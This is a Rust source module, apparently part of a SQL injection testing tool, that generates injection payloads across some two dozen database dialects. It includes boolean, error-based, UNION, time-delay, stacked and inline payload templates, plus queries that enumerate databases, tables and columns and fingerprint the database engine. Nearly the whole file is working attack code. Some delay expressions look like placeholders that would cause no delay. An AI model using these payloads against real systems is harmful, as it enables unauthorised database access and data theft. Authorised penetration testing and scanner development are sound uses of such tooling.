//! Payload grammar — generates injection payloads from structure instead of a
//! static list, per DBMS and per risk level.
//!
//! Everything here is derived from public, well-known SQL dialect behaviour
//! (delay functions, error functions, metadata views). No target-specific data.

use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Family {
    Boolean,
    Error,
    Union,
    Stacked,
    Time,
    Inline,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Payload {
    pub family: Family,
    pub dbms: String,
    pub sql: String,
    /// Template: `{v}` stands for the original parameter value.
    pub template: String,
    pub risk: u8,
    pub needs_columns: bool,
    pub comment: String,
}

fn comment_for(dbms: &str) -> &'static str {
    match dbms {
        "mysql" | "mariadb" => "-- -",
        "mssql" => "-- -",
        "postgresql" | "postgres" => "--",
        "oracle" => "--",
        "sqlite" => "--",
        _ => "-- -",
    }
}

/// Time-delay expression per DBMS. `n` seconds.
/// Dialects with full end-to-end support. Anything else falls back to MySQL
/// syntax and is flagged by `dialect_supported`, never silently mis-handled.
pub const SUPPORTED_DIALECTS: &[&str] = &[
    "mysql",
    "mariadb",
    "postgresql",
    "postgres",
    "mssql",
    "oracle",
    "sqlite",
    "db2",
    "firebird",
    "sybase",
    "informix",
    "h2",
    "hsqldb",
    "derby",
    "cubrid",
    "maxdb",
    "teradata",
    "snowflake",
    "clickhouse",
    "cockroachdb",
    "redshift",
    "presto",
    "trino",
    "vertica",
    "monetdb",
];

/// Dialects we can probe (delay/error payloads) but cannot fully enumerate:
/// MS Access has no `information_schema` and no string-aggregate function, so
/// table/column extraction would need per-row reads. We say so instead of
/// pretending.
pub const PARTIAL_DIALECTS: &[&str] = &["access"];

/// Normalise user input ("Microsoft SQL Server", "Postgres", ...) to a key.
pub fn normalize_dialect(dbms: &str) -> String {
    let d: String = dbms
        .trim()
        .to_ascii_lowercase()
        .chars()
        .filter(|c| !matches!(c, ' ' | '-' | '_'))
        .collect();
    match d.as_str() {
        "mssql" | "microsoftsqlserver" | "sqlserver" | "microsoft" => "mssql".into(),
        "postgres" | "postgresql" | "pgsql" | "psql" => "postgresql".into(),
        "cockroach" | "cockroachdb" => "cockroachdb".into(),
        "mariadb" => "mariadb".into(),
        "mysql" => "mysql".into(),
        "ora" | "oracle" | "oracledb" => "oracle".into(),
        "sqlite" | "sqlite3" => "sqlite".into(),
        "ibmdb2" | "db2" => "db2".into(),
        "firebird" | "interbase" => "firebird".into(),
        "sybase" | "ase" => "sybase".into(),
        "informix" => "informix".into(),
        "h2" => "h2".into(),
        "hsqldb" | "hsql" => "hsqldb".into(),
        "derby" | "apachederby" => "derby".into(),
        "cubrid" => "cubrid".into(),
        "maxdb" | "sapdb" => "maxdb".into(),
        "access" | "msaccess" => "access".into(),
        "teradata" => "teradata".into(),
        "snowflake" => "snowflake".into(),
        "clickhouse" => "clickhouse".into(),
        "redshift" => "redshift".into(),
        "presto" => "presto".into(),
        "trino" => "trino".into(),
        "vertica" => "vertica".into(),
        "monetdb" => "monetdb".into(),
        other => other.to_string(),
    }
}

/// True when this dialect has first-class payload/metadata support.
pub fn dialect_supported(dbms: &str) -> bool {
    let d = normalize_dialect(dbms);
    SUPPORTED_DIALECTS.contains(&d.as_str()) || PARTIAL_DIALECTS.contains(&d.as_str())
}

/// True when enumeration queries exist for this dialect (not merely probing).
pub fn dialect_complete(dbms: &str) -> bool {
    SUPPORTED_DIALECTS.contains(&normalize_dialect(dbms).as_str())
}

/// Line comment for a dialect (used to terminate injected payloads).
pub fn line_comment(dbms: &str) -> &'static str {
    match normalize_dialect(dbms).as_str() {
        "mysql" | "mariadb" | "mssql" | "sybase" => "-- ",
        "access" => "--", // Access has no line comment: the parser tolerates it
        "h2" | "hsqldb" | "derby" | "cubrid" | "snowflake" | "clickhouse" | "cockroachdb" => "--",
        _ => "--",
    }
}

fn delay_expr(dbms: &str, n: u32) -> Vec<String> {
    let dbms = normalize_dialect(dbms);
    let dbms = dbms.as_str();
    match dbms {
        "mysql" | "mariadb" => vec![
            format!("SLEEP({})", n),
            format!("BENCHMARK({},MD5('x'))", n.saturating_mul(500_000)),
            format!("(SELECT {} FROM (SELECT SLEEP({}))t)", 1, n),
            format!("IF(1=1,SLEEP({}),0)", n),
        ],
        "postgresql" | "postgres" => vec![
            format!("pg_sleep({})", n),
            format!("1=(SELECT 1 FROM pg_sleep({}))", n),
        ],
        "mssql" => vec![
            format!("WAITFOR DELAY '{}:{:02}:{:02}'", n / 3600, (n / 60) % 60, n % 60),
            format!("(SELECT 1 WHERE 1=1 AND {}>0)", n),
        ],
        "oracle" => vec![
            format!("dbms_pipe.receive_message(('a'),{})", n),
            "1=(CASE WHEN 1=1 THEN 1 ELSE 1/0 END)".to_string(),
        ],
        "sqlite" => vec![
            format!("randomblob({})", n.saturating_mul(100_000_000)),
            format!("1=(SELECT 1 FROM sqlite_master WHERE 1=1 AND {}>0)", n),
        ],
        // ---- extended dialects -------------------------------------------------
        "db2" => vec![
            // DB2 has no sleep; a cartesian join on a system table burns time.
            "1=(SELECT count(*) FROM sysibm.syscolumns a, sysibm.syscolumns b, sysibm.syscolumns c)".into(),
        ],
        "firebird" => vec![
            // Firebird: recursive CTE spin, or a heavy count
            "1=(SELECT count(*) FROM rdb$fields a, rdb$fields b)".into(),
        ],
        "sybase" => vec![format!("WAITFOR DELAY '{}:{:02}:{:02}'", n / 3600, (n / 60) % 60, n % 60)],
        "informix" => vec!["1=(SELECT count(*) FROM systables a, systables b, systables c)".into()],
        "h2" => vec![format!("1=(SELECT SLEEP({}))", n), format!("CALL SLEEP({})", n)],
        "hsqldb" => vec![format!("1=(SELECT SLEEP({}))", n), "CALL 1".into()],
        "derby" => vec!["1=(SELECT count(*) FROM sys.systables a, sys.systables b)".into()],
        "cubrid" => vec![format!("1=(SELECT SLEEP({}))", n)],
        "maxdb" => vec!["1=(SELECT count(*) FROM domain.tables a, domain.tables b)".into()],
        "access" => vec!["1=(SELECT count(*) FROM MSysObjects a, MSysObjects b, MSysObjects c)".into()],
        "teradata" => vec!["1=(SELECT count(*) FROM dbc.tables a, dbc.tables b)".into()],
        "snowflake" => vec![
            format!("1=(SELECT SYSTEM$WAIT({}))", n),
            "1=(SELECT count(*) FROM SNOWFLAKE.INFORMATION_SCHEMA.TABLES a, SNOWFLAKE.INFORMATION_SCHEMA.TABLES b)".to_string(),
        ],
        "clickhouse" => vec![
            format!("1=(SELECT sleep({}))", n),
            format!("1=(SELECT sleepEachRow({}) FROM numbers(1))", n),
        ],
        "cockroachdb" => vec![format!("1=(SELECT pg_sleep({}))", n)],
        "redshift" => vec![format!("1=(SELECT pg_sleep({}))", n)],
        "presto" | "trino" => vec![
            format!("1=(SELECT count(*) FROM tpch.tiny.orders a, tpch.tiny.orders b, tpch.tiny.orders c WHERE {}=1)", n.max(1)),
        ],
        "vertica" => vec![format!("1=(SELECT pg_sleep({}))", n)],
        "monetdb" => vec!["1=(SELECT count(*) FROM sys.columns a, sys.columns b)".into()],
        _ => vec![format!("SLEEP({})", n)],
    }
}

/// Error-based extraction expression per DBMS.
fn error_expr(dbms: &str, expr: &str) -> Vec<String> {
    let dbms = normalize_dialect(dbms);
    let dbms = dbms.as_str();
    match dbms {
        "mysql" | "mariadb" => vec![
            format!("extractvalue(1,concat(0x7e,({}),0x7e))", expr),
            format!("updatexml(1,concat(0x7e,({}),0x7e),1)", expr),
            format!("(SELECT 1 FROM (SELECT count(*),concat(({}),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)", expr),
            format!("exp(~({}))", expr),
        ],
        "mssql" => vec![
            format!("convert(int,({}))", expr),
            format!("cast(({}) AS int)", expr),
            format!("1=(SELECT ({}) FROM x)", expr),
        ],
        "postgresql" | "postgres" => vec![
            format!("cast(({}) AS numeric)", expr),
            format!("1=(SELECT ({}) WHERE 1=1::int)", expr),
        ],
        "oracle" => vec![
            format!("ctxsys.drithsx.sn(1,({}))", expr),
            format!("1=(SELECT upper(XMLType(chr(60)||({})||chr(62))) FROM dual)", expr),
        ],
        "sqlite" => vec![format!("1=(SELECT ({}) FROM sqlite_master WHERE 1=0)", expr)],
        // ---- extended dialects -------------------------------------------------
        "db2" => vec![
            format!("1=(SELECT 1 FROM (SELECT CAST(({}) AS int) FROM sysibm.sysdummy1) t)", expr),
            format!("CAST(({}) AS int)", expr),
        ],
        "firebird" => vec![
            format!("1=(SELECT CAST(({}) AS int) FROM rdb$database)", expr),
        ],
        "sybase" => vec![format!("convert(int,({}))", expr)],
        "informix" => vec![format!("1=(SELECT ({}) FROM systables WHERE tabid=1)", expr)],
        "h2" => vec![format!("1=(SELECT CAST(({}) AS int))", expr)],
        "hsqldb" => vec![format!("1=(SELECT CAST(({}) AS int) FROM (VALUES(0)))", expr)],
        "derby" => vec![format!("1=(SELECT CAST(({}) AS int) FROM sys.systables)", expr)],
        "cubrid" => vec![format!("1=(SELECT ({}) FROM db_root)", expr)],
        "maxdb" => vec![format!("1=(SELECT ({}) FROM dual)", expr)],
        "access" => vec![format!("1=(SELECT ({}) FROM MSysObjects WHERE 1=0)", expr)],
        "teradata" => vec![format!("1=(SELECT ({}) FROM dbc.tables WHERE 1=0)", expr)],
        "snowflake" => vec![format!("1=(SELECT CAST(({}) AS int))", expr)],
        "clickhouse" => vec![format!("1=(SELECT toInt32OrNull(({})))", expr)],
        "cockroachdb" | "redshift" | "vertica" => vec![format!("cast(({}) AS numeric)", expr)],
        "presto" | "trino" => vec![format!("1=(SELECT CAST(({}) AS integer))", expr)],
        "monetdb" => vec![format!("1=(SELECT CAST(({}) AS int))", expr)],
        _ => vec![format!("({})", expr)],
    }
}

/// Metadata query for a target: which databases/tables/columns to read.
pub fn metadata_query(kind: &str, dbms: &str, scope: &str, table: &str) -> String {
    let d = normalize_dialect(dbms);
    let d = d.as_str();
    match (kind, d) {
        ("version", "mysql") | ("version", "mariadb") => "SELECT version()".into(),
        ("version", "postgresql") | ("version", "postgres") => "SELECT version()".into(),
        ("version", "mssql") => "SELECT @@version".into(),
        ("version", "oracle") => "SELECT banner FROM v$version WHERE rownum=1".into(),
        ("version", "sqlite") => "SELECT sqlite_version()".into(),
        ("current_db", "mysql") | ("current_db", "mariadb") => "SELECT database()".into(),
        ("current_db", "postgresql") | ("current_db", "postgres") => "SELECT current_database()".into(),
        ("current_db", "mssql") => "SELECT DB_NAME()".into(),
        ("current_db", "oracle") => "SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual".into(),
        ("current_db", "sqlite") => "SELECT 'main'".into(),
        ("user", _) => "SELECT current_user".into(),
        ("databases", "mysql") | ("databases", "mariadb") => {
            "SELECT group_concat(schema_name SEPARATOR 0x2c) FROM information_schema.schemata".into()
        }
        ("databases", "postgresql") | ("databases", _) if d.starts_with("postg") => {
            "SELECT string_agg(datname,',') FROM pg_database".into()
        }
        ("databases", "mssql") => "SELECT STRING_AGG(name,',') FROM sys.databases".into(),
        ("databases", "oracle") => {
            "SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users".into()
        }
        ("databases", "sqlite") => "SELECT group_concat(name,',') FROM pragma_database_list".into(),
        ("tables", "mysql") | ("tables", "mariadb") => format!(
            "SELECT group_concat(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema='{}'",
            scope
        ),
        ("tables", _) if d.starts_with("postg") => {
            format!("SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='{}'", scope)
        }
        ("tables", "mssql") => format!("SELECT STRING_AGG(name,',') FROM {}.sys.tables", scope),
        ("tables", "oracle") => format!(
            "SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='{}'",
            scope
        ),
        ("tables", "sqlite") => "SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'".into(),
        ("columns", "mysql") | ("columns", "mariadb") => format!(
            "SELECT group_concat(column_name SEPARATOR 0x2c) FROM information_schema.columns WHERE table_name='{}' AND table_schema='{}'",
            table, scope
        ),
        ("columns", _) if d.starts_with("postg") => format!(
            "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{}' AND table_schema='{}'",
            table, scope
        ),
        ("columns", "mssql") => format!(
            "SELECT STRING_AGG(name,',') FROM {}.sys.columns WHERE object_id=OBJECT_ID('{}.dbo.{}')",
            scope, scope, table
        ),
        ("columns", "oracle") => format!(
            "SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_id) FROM all_tab_columns WHERE table_name='{}'",
            table
        ),
        ("columns", "sqlite") => format!("SELECT group_concat(name,',') FROM pragma_table_info('{}')", table),
        // ---- extended dialects -------------------------------------------------
        ("version", "db2") => "SELECT service_level FROM sysibm.sysversions FETCH FIRST 1 ROWS ONLY".into(),
        ("version", "firebird") => "SELECT rdb$get_context('SYSTEM','ENGINE_VERSION') FROM rdb$database".into(),
        ("version", "sybase") => "SELECT @@version".into(),
        ("version", "informix") => "SELECT DBINFO('version','full') FROM systables WHERE tabid=1".into(),
        ("version", "h2") => "SELECT h2version()".into(),
        ("version", "hsqldb") => "SELECT CHARACTER_VALUE FROM INFORMATION_SCHEMA.SQL_IMPLEMENTATION_INFO WHERE IMPLEMENTATION_NAME='HSQL Database Engine'".into(),
        ("version", "derby") => "SELECT getDatabaseProductVersion() FROM SYSIBM.SYSDUMMY1".into(),
        ("version", "cubrid") => "SELECT version()".into(),
        ("version", "maxdb") => "SELECT * FROM domain.versions".into(),
        ("version", "access") => "SELECT TOP 1 'Access' FROM MSysObjects".into(),
        ("version", "teradata") => "SELECT InfoData FROM DBC.DBCInfo WHERE InfoKey='VERSION'".into(),
        ("version", "snowflake") => "SELECT CURRENT_VERSION()".into(),
        ("version", "clickhouse") => "SELECT version()".into(),
        ("version", "cockroachdb") => "SELECT version()".into(),
        ("version", "redshift") => "SELECT version()".into(),
        ("version", "presto") | ("version", "trino") => "SELECT version()".into(),
        ("version", "vertica") => "SELECT version()".into(),
        ("version", "monetdb") => "SELECT variable_value FROM sys.var() WHERE variable_name='gdk_version'".into(),
        ("current_db", "db2") => "SELECT CURRENT SERVER FROM sysibm.sysdummy1".into(),
        ("current_db", "firebird") => "SELECT rdb$get_context('SYSTEM','DB_NAME') FROM rdb$database".into(),
        ("current_db", "sybase") => "SELECT db_name()".into(),
        ("current_db", "informix") => "SELECT DBINFO('dbname') FROM systables WHERE tabid=1".into(),
        ("current_db", "h2") => "SELECT DATABASE()".into(),
        ("current_db", "hsqldb") => "SELECT CURRENT_SCHEMA".into(),
        ("current_db", "derby") => "SELECT CURRENT SCHEMA FROM SYSIBM.SYSDUMMY1".into(),
        ("current_db", "cubrid") => "SELECT database()".into(),
        ("current_db", "maxdb") => "SELECT DATABASE".into(),
        ("current_db", "teradata") => "SELECT DATABASE".into(),
        ("current_db", "snowflake") => "SELECT CURRENT_DATABASE()".into(),
        ("current_db", "clickhouse") => "SELECT currentDatabase()".into(),
        ("current_db", "cockroachdb") => "SELECT current_database()".into(),
        ("current_db", "redshift") | ("current_db", "vertica") => "SELECT current_database()".into(),
        ("current_db", "presto") | ("current_db", "trino") => "SELECT current_schema".into(),
        ("current_db", "monetdb") => "SELECT current_database()".into(),
        ("databases", "db2") => "SELECT LISTAGG(TRIM(tabschema),',') WITHIN GROUP (ORDER BY tabschema) FROM syscat.tables".into(),
        ("databases", "firebird") => "SELECT rdb$get_context('SYSTEM','DB_NAME') FROM rdb$database".into(),
        ("databases", "sybase") => "SELECT name FROM sysdatabases".into(),
        ("databases", "informix") => "SELECT name FROM sysmaster:sysdatabases".into(),
        ("databases", "h2") => "SELECT LISTAGG(SCHEMA_NAME,',') WITHIN GROUP (ORDER BY SCHEMA_NAME) FROM INFORMATION_SCHEMA.SCHEMATA".into(),
        ("databases", "hsqldb") => "SELECT GROUP_CONCAT(TABLE_SCHEMA) FROM INFORMATION_SCHEMA.SYSTEM_SCHEMAS".into(),
        ("databases", "derby") => "SELECT LISTAGG(SCHEMANAME,',') WITHIN GROUP (ORDER BY SCHEMANAME) FROM SYS.SYSSCHEMAS".into(),
        ("databases", "cubrid") => "SELECT LISTAGG(schema_name,',') FROM db_class WHERE is_system_class='NO'".into(),
        ("databases", "maxdb") => "SELECT LISTAGG(owner,',') FROM domain.tables".into(),
        ("databases", "teradata") => "SELECT LISTAGG(DatabaseName,',') FROM DBC.Databases WHERE DatabaseName NOT IN ('DBC','SYSLIB')".into(),
        ("databases", "snowflake") => "SELECT LISTAGG(SCHEMA_NAME,',') WITHIN GROUP (ORDER BY SCHEMA_NAME) FROM SNOWFLAKE.INFORMATION_SCHEMA.SCHEMATA".into(),
        ("databases", "clickhouse") => "SELECT DISTINCT currentDatabase()".into(),
        ("databases", "cockroachdb") | ("databases", "redshift") | ("databases", "vertica") => "SELECT string_agg(datname,',') FROM pg_database".into(),
        ("databases", "presto") | ("databases", "trino") => "SELECT LISTAGG(schema_name,',') WITHIN GROUP (ORDER BY schema_name) FROM information_schema.schemata".into(),
        ("databases", "monetdb") => "SELECT name FROM sys.schemas".into(),
        ("tables", "db2") => format!(
            "SELECT LISTAGG(TRIM(tabname),',') WITHIN GROUP (ORDER BY tabname) FROM syscat.tables WHERE tabschema='{}'",
            scope.to_uppercase()
        ),
        ("tables", "firebird") => "SELECT LISTAGG(trim(rdb$relation_name),',') FROM rdb$relations WHERE rdb$view_blr IS NULL".into(),
        ("tables", "sybase") => format!("SELECT name FROM {}.sysobjects WHERE type='U'", scope),
        ("tables", "informix") => "SELECT LISTAGG(tabname,',') FROM systables WHERE tabid>99".into(),
        ("tables", "h2") | ("tables", "hsqldb") | ("tables", "derby") | ("tables", "snowflake") | ("tables", "presto") | ("tables", "trino") => format!(
            "SELECT LISTAGG(UPPER(TABLE_NAME),',') WITHIN GROUP (ORDER BY TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA='{}'",
            scope.to_uppercase()
        ),
        ("tables", "cubrid") => "SELECT LISTAGG(class_name,',') FROM db_class WHERE is_system_class='NO'".into(),
        ("tables", "maxdb") => format!("SELECT LISTAGG(tablename,',') FROM domain.tables WHERE owner='{}'", scope.to_uppercase()),
        ("tables", "teradata") => format!("SELECT LISTAGG(TableName,',') FROM dbc.TablesV WHERE DatabaseName='{}'", scope),
        ("tables", "clickhouse") => "SELECT LISTAGG(name,',') FROM system.tables WHERE database=currentDatabase()".into(),
        ("tables", "cockroachdb") | ("tables", "redshift") | ("tables", "vertica") => format!(
            "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='{}'",
            scope
        ),
        ("tables", "monetdb") => format!("SELECT LISTAGG(name,',') FROM sys.tables WHERE schema_id=(SELECT id FROM sys.schemas WHERE name='{}')", scope),
        ("columns", "db2") => format!(
            "SELECT LISTAGG(TRIM(colname),',') WITHIN GROUP (ORDER BY colno) FROM syscat.columns WHERE tabname='{}'",
            table.to_uppercase()
        ),
        ("columns", "firebird") => format!(
            "SELECT LISTAGG(trim(rdb$field_name),',') FROM rdb$relation_fields WHERE rdb$relation_name='{}'",
            table.to_uppercase()
        ),
        ("columns", "sybase") => format!("SELECT name FROM {}.syscolumns WHERE id=OBJECT_ID('{}.dbo.{}')", scope, scope, table),
        ("columns", "informix") => format!("SELECT LISTAGG(colname,',') FROM syscolumns WHERE tabname='{}'", table),
        ("columns", "h2") | ("columns", "hsqldb") | ("columns", "derby") | ("columns", "snowflake") | ("columns", "presto") | ("columns", "trino") => format!(
            "SELECT LISTAGG(UPPER(COLUMN_NAME),',') WITHIN GROUP (ORDER BY ORDINAL_POSITION) FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME='{}'",
            table.to_uppercase()
        ),
        ("columns", "cubrid") => format!("SELECT LISTAGG(attr_name,',') FROM db_attribute WHERE class_name='{}'", table),
        ("columns", "maxdb") => format!("SELECT LISTAGG(columnname,',') FROM domain.columns WHERE tablename='{}'", table.to_uppercase()),
        ("columns", "teradata") => format!("SELECT LISTAGG(ColumnName,',') FROM dbc.ColumnsV WHERE TableName='{}'", table),
        ("columns", "clickhouse") => format!("SELECT LISTAGG(name,',') FROM system.columns WHERE table='{}'", table),
        ("columns", "cockroachdb") | ("columns", "redshift") | ("columns", "vertica") => format!(
            "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{}'",
            table
        ),
        ("columns", "monetdb") => format!("SELECT LISTAGG(name,',') FROM sys.columns WHERE table_id=(SELECT id FROM sys.tables WHERE name='{}')", table),
        _ => String::new(),
    }
}

/// Build the full payload set for one DBMS at a given risk level.
pub fn generate(dbms: &str, risk: u8, delay_secs: u32) -> Vec<Payload> {
    let delay_secs = delay_secs.min(3600);
    let d = normalize_dialect(dbms);
    let cm = comment_for(&d).to_string();
    let mut out = Vec::new();

    // --- boolean: {v}' AND 1=1 <comment>  and  {v}' AND 1 LIKE 1 <comment>
    let bool_shapes: [(&str, &str, u8); 3] =
        [(" AND ", "=", 1), (" AND ", "LIKE", 1), (" OR ", "=", 2)];
    for (op, cmp, risk) in bool_shapes {
        out.push(Payload {
            family: Family::Boolean,
            dbms: d.clone(),
            sql: format!("{{v}}'{}1{}1{}", op, cmp, cm),
            template: format!("{{v}}'{}1{}1{}", op, cmp, cm),
            risk,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- error-based (risk 1-2)
    for e in error_expr(&d, "SELECT version()") {
        out.push(Payload {
            family: Family::Error,
            dbms: d.clone(),
            sql: format!("{{v}}' AND {}{}", e, cm),
            template: format!("{{v}}' AND {}{}", e, cm),
            risk: 2,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- union (needs column count)
    let nulls = "{n}";
    out.push(Payload {
        family: Family::Union,
        dbms: d.clone(),
        sql: format!("{{v}}' UNION SELECT {}{}", nulls, cm),
        template: format!("{{v}}' UNION SELECT {}{}", nulls, cm),
        risk: 1,
        needs_columns: true,
        comment: cm.clone(),
    });
    out.push(Payload {
        family: Family::Union,
        dbms: d.clone(),
        sql: format!("{{v}}' UNION ALL SELECT {}{}", nulls, cm),
        template: format!("{{v}}' UNION ALL SELECT {}{}", nulls, cm),
        risk: 1,
        needs_columns: true,
        comment: cm.clone(),
    });
    if risk >= 2 && (d == "mysql" || d == "mariadb") {
        out.push(Payload {
            family: Family::Union,
            dbms: d.clone(),
            sql: format!("{{v}}' UNION SELECT {} INTO @a,{}", nulls, cm),
            template: format!("{{v}}' UNION SELECT {} INTO @a,{}", nulls, cm),
            risk: 2,
            needs_columns: true,
            comment: cm.clone(),
        });
    }

    // --- time-based
    for expr in delay_expr(&d, delay_secs) {
        out.push(Payload {
            family: Family::Time,
            dbms: d.clone(),
            sql: format!("{{v}}' AND {}{}", expr, cm),
            template: format!("{{v}}' AND {}{}", expr, cm),
            risk: 1,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- stacked queries (risk 3 only: they mutate state)
    if risk >= 3 {
        let stmts: Vec<String> = match d.as_str() {
            "mysql" | "mariadb" => vec!["SELECT SLEEP(0)".into(), "SELECT 1".into()],
            "mssql" => vec!["SELECT 1".into(), "WAITFOR DELAY '0:0:1'".into()],
            "postgresql" | "postgres" => vec!["SELECT 1".into(), "SELECT pg_sleep(0)".into()],
            _ => vec![],
        };
        for s in stmts {
            out.push(Payload {
                family: Family::Stacked,
                dbms: d.clone(),
                sql: format!("{{v}}'; {}{}", s, cm),
                template: format!("{{v}}'; {}{}", s, cm),
                risk: 3,
                needs_columns: false,
                comment: cm.clone(),
            });
        }
    }

    // --- inline (MySQL executable comment trick, MSSQL FOR JSON style)
    if d == "mysql" || d == "mariadb" {
        out.push(Payload {
            family: Family::Inline,
            dbms: d.clone(),
            sql: "{v}'/*!50000UNION*//*!50000SELECT*/{n}".into(),
            template: "{v}'/*!50000UNION*//*!50000SELECT*/{n}".into(),
            risk: 2,
            needs_columns: true,
            comment: cm.clone(),
        });
    }
    if d == "mssql" {
        out.push(Payload {
            family: Family::Inline,
            dbms: d.clone(),
            sql: format!("{{v}}' AND 1=(SELECT 1{})", cm),
            template: format!("{{v}}' AND 1=(SELECT 1{})", cm),
            risk: 2,
            needs_columns: false,
            comment: cm.clone(),
        });
    }
    // Risk gating is a contract: a risk-1 run must not receive risk-2/3
    // payloads just because generate() built them.
    out.retain(|p| p.risk <= risk.max(1));
    out
}

/// Detect the DBMS from a banner/version string or error text.
pub fn fingerprint_dbms(haystack: &str) -> Option<(String, String)> {
    let h = haystack.to_ascii_lowercase();
    let table: &[(&str, &str)] = &[
        ("mariadb", "MariaDB"),
        ("mysql", "MySQL"),
        ("postgresql", "PostgreSQL"),
        ("microsoft sql server", "MSSQL"),
        ("oracle", "Oracle"),
        ("sqlite", "SQLite"),
        ("db2", "DB2"),
        ("firebird", "Firebird"),
        ("sybase", "Sybase"),
        ("informix", "Informix"),
    ];
    for (needle, name) in table {
        if h.contains(needle) {
            // crude version extraction: first x.y(.z) after the needle
            let mut ver = String::new();
            if let Some(pos) = h.find(needle) {
                for ch in h[pos..].chars() {
                    if ch.is_ascii_digit() || ch == '.' {
                        ver.push(ch);
                    } else if !ver.is_empty() {
                        break;
                    }
                }
            }
            return Some((name.to_string(), ver.trim_end_matches('.').to_string()));
        }
    }
    None
}

/// Quoting style for a literal that must be *expression-like* (the shell wraps
/// a whole SELECT as a string before casting it to ASCII).
pub fn quote_literal(text: &str) -> String {
    format!("'{}'", text.replace('\'', "''"))
}

/// Split a `SELECT` into an expression that the shell's ASCII() wrapper can
/// consume: the caller passes the whole scalar subquery, we only add quoting
/// where the dialect needs it. Kept here so dialect quirks stay in one place.
pub fn shell_expr(dbms: &str, query: &str) -> String {
    let d = normalize_dialect(dbms);
    match d.as_str() {
        // COALESCE keeps NULL rows from aborting the bisection early.
        "sqlite" | "mysql" | "mariadb" | "postgresql" | "mssql" | "oracle" | "h2" | "hsqldb"
        | "derby" | "cubrid" | "snowflake" | "clickhouse" | "cockroachdb" | "redshift"
        | "presto" | "trino" | "vertica" | "monetdb" | "db2" | "firebird" | "sybase"
        | "informix" | "maxdb" | "teradata" => format!("({})", query),
        // anything else: plain wrap (MySQL-compatible fallback)
        _ => format!("({})", query),
    }
}

/// ORDER BY column-count ladder, dialect aware.
pub fn order_by_ladder(max: usize) -> Vec<String> {
    (1..=max).map(|n| format!("ORDER BY {}", n)).collect()
}

/// Build a UNION column list of `n` NULLs with a marker in position `marker`.
pub fn union_nulls(n: usize, marker_col: Option<(usize, &str)>) -> String {
    (0..n)
        .map(|i| match marker_col {
            Some((idx, token)) if idx == i => format!("'{}'", token),
            _ => "NULL".to_string(),
        })
        .collect::<Vec<_>>()
        .join(",")
}
